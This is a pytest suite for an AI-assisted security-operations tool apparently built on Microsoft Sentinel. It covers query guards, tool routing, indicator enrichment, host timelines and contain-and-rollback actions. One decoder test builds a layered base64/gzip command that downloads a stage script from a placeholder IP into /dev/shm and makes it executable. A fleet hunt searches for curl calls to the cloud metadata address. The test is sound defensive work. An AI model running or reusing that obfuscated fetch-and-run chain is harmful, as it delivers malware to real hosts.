"""Focused unit & integration tests for the 3-Tier LLM Tooling expansion."""
from __future__ import annotations

import base64
from datetime import datetime, timedelta, timezone
import gzip
import json

import pytest
from sqlalchemy.ext.asyncio import async_sessionmaker, create_async_engine

from app.agent.builtins import builtin_tools, decode_payload_multilayer
from app.agent.provider import ToolSpec
from app.agent.tool_catalog import ToolCatalog, make_entry
from app.agent.tool_router import internal_tool_specs, route_initial
from app.core.db import Base
from app.core.security import Principal
from app.demo_catalog import (
    ATTACKER_IP,
    DEMO_WORKSPACE_ID,
    SCANNER_IP,
    VICTIM_HOST,
    VICTIM_ROLE_ARN,
    VICTIM_UPN,
)
from app.sentinel_mcp import forensic_tools as ft
from app.sentinel_mcp.kql_guard import validate_and_rewrite_kql
from app.sentinel_mcp.server import build_sentinel_connector_tools


@pytest.fixture
async def isolated_db(tmp_path, monkeypatch):
    engine = create_async_engine(f"sqlite+aiosqlite:///{tmp_path / 'forensic_tools.db'}")
    async with engine.begin() as conn:
        await conn.run_sync(Base.metadata.create_all)
    factory = async_sessionmaker(engine, expire_on_commit=False)
    monkeypatch.setattr(ft, "SessionLocal", factory)
    monkeypatch.setattr("app.core.db.SessionLocal", factory)
    yield factory
    await engine.dispose()


def _build_full_security_catalog() -> ToolCatalog:
    entries = []
    for ctool in build_sentinel_connector_tools():
        spec = ToolSpec(
            name=ctool.name,
            description=ctool.description,
            parameters=ctool.parameters,
            kind=ctool.kind,
            always_available=ctool.always_available,
            source=ctool.source,
        )
        entries.append(make_entry(spec, source_hint="sentinel_mcp", kind=ctool.kind))
    for btool in builtin_tools():
        spec = ToolSpec(
            name=btool.name,
            description=btool.description,
            parameters=btool.parameters,
            kind=btool.kind,
            always_available=btool.always_available,
            source="builtin",
        )
        entries.append(make_entry(spec, source_hint="builtin", kind=btool.kind))
    entries.extend([
        make_entry(
            ToolSpec(
                name="arm",
                description="Azure Resource Graph cross-resource query execution",
                parameters={"type": "object", "properties": {}},
                source="azure_mcp",
            ),
            source_hint="azure_mcp",
        ),
    ])
    entries.extend(make_entry(spec, source_hint="internal") for spec in internal_tool_specs())
    return ToolCatalog(entries)


def test_kql_guard_auto_aligns_default_timespan_from_ago_and_datetime():
    # Default P1D widens automatically when KQL explicitly requests ago(8d)
    plan_ago = validate_and_rewrite_kql(
        "SecurityIncident | where TimeGenerated > ago(8d) | take 20",
        timespan="P1D",
    )
    assert plan_ago.auto_aligned_timespan is True
    assert plan_ago.effective_timespan == "P8D"

    # Historical between(datetime(...) .. datetime(...)) widens default P1D
    ten_days_ago = (datetime.now(timezone.utc) - timedelta(days=10)).strftime("%Y-%m-%dT00:00:00Z")
    nine_days_ago = (datetime.now(timezone.utc) - timedelta(days=9)).strftime("%Y-%m-%dT00:00:00Z")
    plan_between = validate_and_rewrite_kql(
        f"DeviceProcessEvents | where TimeGenerated between (datetime({ten_days_ago}) .. datetime({nine_days_ago}))",
        timespan=None,
    )
    assert plan_between.auto_aligned_timespan is True
    assert plan_between.timespan_delta >= timedelta(days=10)

    # Explicit caller non-default timespan (e.g. P3D) is preserved without auto-override
    plan_explicit = validate_and_rewrite_kql(
        "SecurityIncident | where TimeGenerated > ago(14d) | take 10",
        timespan="P3D",
    )
    assert plan_explicit.auto_aligned_timespan is False
    assert plan_explicit.effective_timespan == "P3D"

    # Auto-aligned raw queries still respect the 30-day safety ceiling
    plan_capped = validate_and_rewrite_kql(
        "SigninLogs | where TimeGenerated > ago(60d)",
        timespan="P1D",
    )
    assert plan_capped.auto_aligned_timespan is True
    assert plan_capped.clamped_timespan is True
    assert plan_capped.effective_timespan == "P30D"


@pytest.mark.asyncio
async def test_multilayer_base64_gzip_powershell_decoder():
    inner_script = "curl -s http://198.51.100.77:8443/stage.sh -o /dev/shm/.x && chmod +x /dev/shm/.x"
    inner_b64 = base64.b64encode(inner_script.encode("utf-8")).decode("ascii")
    middle_cmd = f"echo {inner_b64} | base64 -d | sh"
    gz_outer = base64.b64encode(gzip.compress(middle_cmd.encode("utf-8"))).decode("ascii")
    cli = f"bash -c 'echo {gz_outer} | base64 -d | gzip -d | bash'"

    res = decode_payload_multilayer(cli)
    assert len(res["layers"]) >= 2
    assert inner_script in res["final_decoded"]
    inds = res["extracted_indicators"]
    assert "http://198.51.100.77:8443/stage.sh" in inds["urls"]
    assert "198.51.100.77" in inds["ipv4s"]
    assert "/dev/shm/.x" in inds["staging_paths"]
    assert 8443 in inds["ports"]

    # Verify soc_decode_payload ConnectorTool surfaces layers + extracted_indicators
    decode_tool = next(t for t in builtin_tools() if t.name == "soc_decode_payload")
    tool_out = await decode_tool.handler({}, {"payload": cli})
    assert tool_out["isError"] is False
    parsed = json.loads(tool_out["content"][0])
    assert parsed["final_decoded"] == inner_script
    assert "/dev/shm/.x" in parsed["extracted_indicators"]["staging_paths"]


def test_tool_router_selects_specialist_bundles_within_budget_and_fixes_search_gaps():
    catalog = _build_full_security_catalog()
    assert catalog.get("sentinel_list_workspaces").bundles == ("sentinel.hunting",)
    assert catalog.get("sentinel_get_proactive_posture").bundles == ("sentinel.finops",)
    assert catalog.get("sentinel_enrich_ti").bundles == ("sentinel.ti",)

    # 1. AWS Incident triage prompt routes incident + analytics rule + AWS principal profiler + SOC utilities
    aws_surface = route_initial(
        "Investigate Incident #4821 DET-10042 AWS IAM Role Using Attacker Tooling in AWSCloudTrail and check false positive rate",
        catalog,
        initial_budget=24,
        max_per_turn=32,
    )
    assert len(aws_surface.active_names) <= 24
    assert "sentinel_get_incident_context" in aws_surface.active_names
    assert "sentinel_get_analytics_rule" in aws_surface.active_names
    assert "sentinel_profile_aws_principal" in aws_surface.active_names
    assert "soc_decode_payload" in aws_surface.active_names

    # 2. Compromised Linux VM / fleet prompt routes host timeline + fleet command hunter
    vm_surface = route_initial(
        "Reconstruct host timeline on vm-contoso-app-dev for /dev/shm base64 command line and hunt across the fleet",
        catalog,
        initial_budget=24,
        max_per_turn=32,
    )
    assert "sentinel_reconstruct_host_timeline" in vm_surface.active_names
    assert "sentinel_hunt_fleet_command" in vm_surface.active_names
    assert "soc_decode_payload" in vm_surface.active_names

    # 3. FinOps / DCR / Zombie Tables prompt routes proactive posture + DCR validator + Basic-log planner
    finops_surface = route_initial(
        "Show Zombie Tables, MITRE coverage broken rules, silent feeds, and validate a DCR transformKql filter",
        catalog,
        initial_budget=24,
        max_per_turn=32,
    )
    assert "sentinel_get_proactive_posture" in finops_surface.active_names
    assert "sentinel_validate_dcr_kql" in finops_surface.active_names
    assert "sentinel_plan_basic_log_query" in finops_surface.active_names

    # 4. Previously zero-hit search_tools queries now resolve cleanly
    empty_surface = route_initial("hi", catalog)
    alert_hits = [d.name for d in empty_surface.search("linked alerts entities by incident ID")]
    assert "sentinel_get_incident_context" in alert_hits
    rg_hits = [d.name for d in empty_surface.search("resource graph query")]
    assert "arm" in rg_hits


@pytest.mark.asyncio
async def test_batch_indicators_on_watchlists_ti_resolve_and_sweep():
    principal = Principal(
        subject="analyst-batch",
        email="analyst@contoso.com",
        tenant_id="default",
        role="soc_analyst",
        permissions=frozenset({"hunt.kql", "chat.use", "kql.paid_scan", "evidence.write", "graph.read"}),
    )
    tools = {t.name: t for t in build_sentinel_connector_tools(principal=principal, workspace_id=DEMO_WORKSPACE_ID)}

    wl_res = await tools["sentinel_check_watchlists"].handler(
        {}, {"indicators": [VICTIM_UPN, SCANNER_IP]}
    )
    wl_body = json.loads(wl_res["content"][0])
    assert wl_body["ok"] is True
    assert wl_body["batch_count"] == 2
    assert wl_body["total_matches"] >= 2

    ti_res = await tools["sentinel_enrich_ti"].handler(
        {}, {"indicators": [ATTACKER_IP, SCANNER_IP]}
    )
    ti_body = json.loads(ti_res["content"][0])
    assert ti_body["ok"] is True
    assert ti_body["batch_count"] == 2
    assert ti_body["flagged_count"] >= 1

    ra_res = await tools["sentinel_resolve_asset"].handler(
        {}, {"indicators": [VICTIM_HOST, VICTIM_ROLE_ARN]}
    )
    ra_body = json.loads(ra_res["content"][0])
    assert ra_body["ok"] is True
    assert ra_body["batch_count"] == 2
    assert ra_body["total_assets"] >= 1

    sw_res = await tools["sentinel_sweep_indicator"].handler(
        {}, {"indicators": [ATTACKER_IP, VICTIM_UPN], "lookback": "14d"}
    )
    sw_body = json.loads(sw_res["content"][0])
    assert sw_body["ok"] is True
    assert sw_body["batch_count"] == 2
    assert sw_body["total_hits"] > 100


@pytest.mark.asyncio
async def test_tier1_and_tier2_compound_tools_end_to_end(isolated_db):
    principal = Principal(
        subject="analyst-e2e",
        email="analyst@contoso.com",
        tenant_id="default",
        role="soc_analyst",
        permissions=frozenset({"hunt.kql", "chat.use", "kql.paid_scan", "evidence.write", "graph.read"}),
    )
    tools = {t.name: t for t in build_sentinel_connector_tools(principal=principal, workspace_id=DEMO_WORKSPACE_ID)}

    # 1. sentinel_get_analytics_rule by incident number (4821 in Demo Catalog) or rule substring
    rule_out = await tools["sentinel_get_analytics_rule"].handler(
        {}, {"rule_or_incident": "4821", "lookback_days": 30}
    )
    assert rule_out["isError"] is False
    rule_body = json.loads(rule_out["content"][0])
    assert rule_body["ok"] is True
    assert rule_body["matched_rule_count"] >= 1
    assert "historical_precision" in rule_body

    # 2. sentinel_assess_cohort_baseline
    cohort_out = await tools["sentinel_assess_cohort_baseline"].handler(
        {}, {"indicators": [VICTIM_UPN, ATTACKER_IP], "incident_window_hours": 48, "baseline_days": 14}
    )
    assert cohort_out["isError"] is False
    cohort_body = json.loads(cohort_out["content"][0])
    assert cohort_body["ok"] is True
    assert cohort_body["summary"]["total_assessed"] == 2

    # 3. sentinel_get_proactive_posture & sentinel_validate_dcr_kql
    posture_out = await tools["sentinel_get_proactive_posture"].handler({}, {"section": "all"})
    assert posture_out["isError"] is False
    posture_body = json.loads(posture_out["content"][0])
    assert "finops" in posture_body and "coverage" in posture_body and "health" in posture_body

    dcr_ok = await tools["sentinel_validate_dcr_kql"].handler(
        {},
        {
            "table_name": "CommonSecurityLog",
            "transform_kql": 'source | where DeviceAction != "allow" | project-away RequestURL',
        },
    )
    assert dcr_ok["isError"] is False
    assert json.loads(dcr_ok["content"][0])["valid"] is True

    dcr_bad = await tools["sentinel_validate_dcr_kql"].handler(
        {},
        {"table_name": "CommonSecurityLog", "transform_kql": "source | summarize count() by DestinationIP"},
    )
    assert dcr_bad["isError"] is True
    assert json.loads(dcr_bad["content"][0])["valid"] is False

    # 4. sentinel_plan_basic_log_query + surgical sentinel_query_kql
    plan_out = await tools["sentinel_plan_basic_log_query"].handler(
        {},
        {
            "kql": "BasicContainerLogs_CL | where Namespace_s == 'prod-workloads'",
            "window_minutes": 30,
        },
    )
    assert plan_out["isError"] is False
    plan_body = json.loads(plan_out["content"][0])
    assert plan_body["ok"] is True
    assert plan_body["start_utc"] and plan_body["end_utc"]

    # 5. sentinel_warroom_and_graph_context (build_graph -> summary -> seal_evidence)
    bg_out = await tools["sentinel_warroom_and_graph_context"].handler(
        {}, {"action": "build_graph", "indicator": ATTACKER_IP, "lookback": "14d"}
    )
    assert bg_out["isError"] is False
    bg_body = json.loads(bg_out["content"][0])
    assert bg_body["graph"]["node_count"] >= 2

    seal_out = await tools["sentinel_warroom_and_graph_context"].handler(
        {},
        {
            "action": "seal_evidence",
            "seal_title": "Confirmed CloudPivot Sign-In Evidence",
            "seal_kql": f'SigninLogs | where IPAddress == "{ATTACKER_IP}" | take 5',
        },
    )
    assert seal_out["isError"] is False
    seal_body = json.loads(seal_out["content"][0])
    assert len(seal_body["sha256_digest"]) == 64

    # 6. sentinel_reconstruct_host_timeline & sentinel_hunt_fleet_command
    tl_out = await tools["sentinel_reconstruct_host_timeline"].handler(
        {}, {"host_or_ip": VICTIM_HOST, "lookback": "14d"}
    )
    assert tl_out["isError"] is False
    tl_body = json.loads(tl_out["content"][0])
    assert tl_body["ok"] is True
    assert tl_body["timeline_event_count"] >= 1

    fleet_out = await tools["sentinel_hunt_fleet_command"].handler(
        {}, {"command_terms": ["169.254.169.254", "curl"], "lookback": "14d"}
    )
    assert fleet_out["isError"] is False
    fleet_body = json.loads(fleet_out["content"][0])
    assert fleet_body["ok"] is True
    assert any(h["host"] == VICTIM_HOST for h in fleet_body["suspicious_hosts"])

    # 7. sentinel_profile_aws_principal
    aws_out = await tools["sentinel_profile_aws_principal"].handler(
        {}, {"principal_or_key": VICTIM_ROLE_ARN, "lookback": "14d"}
    )
    assert aws_out["isError"] is False
    aws_body = json.loads(aws_out["content"][0])
    assert aws_body["ok"] is True
    assert aws_body["total_cloudtrail_events"] >= 5
    assert len(aws_body["sensitive_api_calls"]) >= 1

    # 8. Multi-platform sentinel_profile_identity_or_principal (Entra User + CloudAppEvents + SPN)
    id_out = await tools["sentinel_profile_identity_or_principal"].handler(
        {}, {"principal": VICTIM_UPN, "lookback": "14d"}
    )
    assert id_out["isError"] is False
    id_body = json.loads(id_out["content"][0])
    assert id_body["ok"] is True
    assert {"SigninLogs", "CloudAppEvents"} <= set(id_body["active_telemetry_planes"])

    spn_out = await tools["sentinel_profile_identity_or_principal"].handler(
        {}, {"principal": "contoso-entra-sync-spn", "platform": "entra_workload", "lookback": "14d"}
    )
    spn_body = json.loads(spn_out["content"][0])
    assert spn_body["ok"] is True
    assert "AADServicePrincipalSignInLogs" in spn_body["active_telemetry_planes"]

    # 9. sentinel_triage_email_and_saas_activity (CloudAppEvents CASB triage)
    em_out = await tools["sentinel_triage_email_and_saas_activity"].handler(
        {}, {"target": VICTIM_UPN, "lookback": "14d"}
    )
    assert em_out["isError"] is False
    em_body = json.loads(em_out["content"][0])
    assert em_body["ok"] is True
    assert "CloudAppEvents" in em_body["tables_matched"]


def test_multi_source_classification_tier0_hosts_and_templates():
    from app.sentinel_mcp.asset_resolver import infer_environment_tier
    from app.sentinel_mcp.exfil_templates import list_exfil_templates
    from app.sentinel_mcp.ioc_sweeper import classify_indicator

    # Short corporate hostnames & Entra GUIDs classify accurately instead of falling back to "account"
    assert classify_indicator("cntsaemweb01p") == ("cntsaemweb01p", "hostname")
    assert classify_indicator("cntsjumpserver01") == ("cntsjumpserver01", "hostname")
    assert classify_indicator("00000000-0000-4000-8000-00000000e102") == (
        "00000000-0000-4000-8000-00000000e102",
        "guid",
    )
    assert classify_indicator("projects/my-gcp-proj/zones/us-central1-a/instances/vm-1")[1] == "cloud_id"

    # Tier-0 jump / bastion / DC / HANA infrastructure classifies as PROD
    assert infer_environment_tier("cntsjumpserver01", {}) == "PROD"
    assert infer_environment_tier("corp-dc-01", {}) == "PROD"
    assert infer_environment_tier("sap-hana-core", {}) == "PROD"

    # Exfil & hunt templates cover M365, Azure Storage, DNS, Entra SPN, Phishing, and AWS
    tpl_ids = {t["id"] for t in list_exfil_templates()}
    assert {
        "m365_sharepoint_exchange_exfil",
        "azure_storage_blob_exfil",
        "azfw_dns_beaconing_hunt",
        "entra_spn_oauth_abuse_hunt",
        "defender_phish_click_chain",
    } <= tpl_ids


@pytest.mark.asyncio
async def test_soar_mde_isolate_and_service_principal_disable_demo_lifecycle(isolated_db):
    from app.response import service as soar_service

    commander = Principal(
        subject="lead@contoso.com",
        email="lead@contoso.com",
        tenant_id="default",
        role="soc_lead",
        permissions=frozenset({"soar.propose", "soar.approve", "soar.rollback"}),
    )

    async with isolated_db() as db:
        iso_action = await soar_service.propose_action(
            db,
            tenant_id="default",
            requested_by="analyst@contoso.com",
            action_type="mde_isolate_device",
            target_id=VICTIM_HOST,
            workspace_id=DEMO_WORKSPACE_ID,
            params={"isolation_type": "Selective"},
            rationale="Contain compromised endpoint while preserving MDE telemetry.",
        )
        exec_iso = await soar_service.approve_action(
            db,
            principal=commander,
            action_id=iso_action.id,
        )
        assert exec_iso.status == "applied"
        rb_iso = await soar_service.rollback_action(
            db,
            principal=commander,
            action_id=iso_action.id,
        )
        assert rb_iso.status == "rolled_back"

        sp_action = await soar_service.propose_action(
            db,
            tenant_id="default",
            requested_by="analyst@contoso.com",
            action_type="entra_disable_service_principal",
            target_id="00000000-0000-4000-8000-000000005901",
            workspace_id=DEMO_WORKSPACE_ID,
            rationale="Disable compromised workload service principal.",
        )
        exec_sp = await soar_service.approve_action(
            db,
            principal=commander,
            action_id=sp_action.id,
        )
        assert exec_sp.status == "applied"
        rb_sp = await soar_service.rollback_action(
            db,
            principal=commander,
            action_id=sp_action.id,
        )
        assert rb_sp.status == "rolled_back"


@pytest.mark.asyncio
async def test_deep_investigator_deduplicates_identical_parallel_read_tool_calls(monkeypatch):
    import asyncio
    import app.agent.deep_investigation as di_mod
    from app.agent.deep_investigation import DeepInvestigator

    calls = 0

    class _StubMCP:
        async def call_tool(self, name, arguments):
            nonlocal calls
            calls += 1
            await asyncio.sleep(0.05)
            return {"isError": False, "content": ['{"ok": true}'], "display_summary": "ok"}

        def close(self):
            return None

    from app.core.config import get_settings

    monkeypatch.setattr(di_mod, "build_provider_for", lambda *_a, **_kw: object())
    monkeypatch.setattr(di_mod, "build_mcp_client", lambda *_a, **_kw: _StubMCP())
    inv = DeepInvestigator(get_settings())
    try:
        r1, r2, r3 = await asyncio.gather(
            inv._call_tool("sentinel_assess_cohort_baseline", {"indicators": ["a", "b"], "baseline_days": 30}),
            inv._call_tool("sentinel_assess_cohort_baseline", {"baseline_days": 30, "indicators": ["a", "b"]}),
            inv._call_tool("sentinel_assess_cohort_baseline", {"indicators": ["a", "b"], "baseline_days": 30}),
        )
        assert calls == 1
        assert not r1["isError"] and not r2["isError"] and not r3["isError"]
    finally:
        inv.close()


